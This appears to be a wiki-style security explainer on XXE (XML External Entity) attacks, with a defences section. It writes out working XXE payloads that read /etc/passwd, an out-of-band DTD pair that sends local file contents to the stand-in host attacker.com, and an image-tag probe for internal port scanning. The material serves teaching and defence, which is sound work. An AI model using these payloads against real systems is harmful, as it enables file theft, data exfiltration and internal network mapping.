# XXE — XML External Entity

**XXE** is an attack against applications that parse XML input. The XML standard includes support for **External General Parsed Entities** — references to external resources that the parser fetches and includes in the document. An attacker who can supply XML to a parser can exploit this to read local files, perform server-side request forgery (SSRF), or exfiltrate data.

---

## How it works

### Basic XXE — read a local file

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE test [
    <!ENTITY xxeattack SYSTEM "file:///etc/passwd">
]>
<xxx>&xxeattack;</xxx>
```

The parser expands `&xxeattack;` by reading `/etc/passwd` and includes its content in the response. An attacker who receives this response now has the contents of a sensitive system file.

### Document Type Definition (DTD)

- XML documents have an associated **DTD** that defines structure and attributes.
- DTDs can be provided **externally** to the document.
- The DTD mechanism was designed before security was a primary concern.

---

## Out-of-Band XXE

When the server's response does not directly reflect the parsed content, attackers use out-of-band channels to exfiltrate data:

**Request sent to vulnerable server:**
```xml
<!DOCTYPE data [
    <!ENTITY % file SYSTEM "file:///etc/lsb-release">
    <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
    %dtd;
]>
<data>&send;</data>
```

**Attacker's DTD (`attacker.com/evil.dtd`):**
```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?collect=%file;'>">
%all;
```

The target server reads the local file, then makes an outbound HTTP request to the attacker's server carrying the file contents in the URL parameter.

---

## Timing Leaks / Port Scanning via XXE

An XXE vulnerability inside a browser context (`<img src="...">`) can be used to **scan internal IP addresses**:

```html
<img src="http://192.168.1.30:4444">
```

- If the port is closed → immediate error response (`onError()` fires quickly).
- If the port is open → response takes longer (connection established, then dropped).
- If the port is filtered → timeout.

This lets an attacker map internal services behind a firewall.

---

## Real-world example

Researchers received **$10,000** from Google in 2014 after exploiting an XXE vulnerability in the Google Toolbar Button Gallery. The attack returned `/etc/passwd` content including multiple system accounts.

---

## Defences

- **Disable external entity processing** — the simplest fix. Configure your XML parser to reject `DOCTYPE` declarations or disable external entity expansion. In most parsers this is one flag.
- **Use a safer data format** — JSON, YAML, or protobuf for API inputs; avoid XML where not required.
- **Input validation** — reject XML input that contains a `DOCTYPE` declaration.
- **Network egress filtering** — limits out-of-band exfiltration even if the vulnerability exists.
- **Least privilege** — the application process should not be able to read sensitive files like `/etc/passwd`.

---

## See also

- **[Concepts/CSRF](Concepts/CSRF)** — SSRF is a related server-side request issue
- **[Concepts/Attack-Surface](Concepts/Attack-Surface)**
- **[Concepts/XSS](Concepts/XSS)**
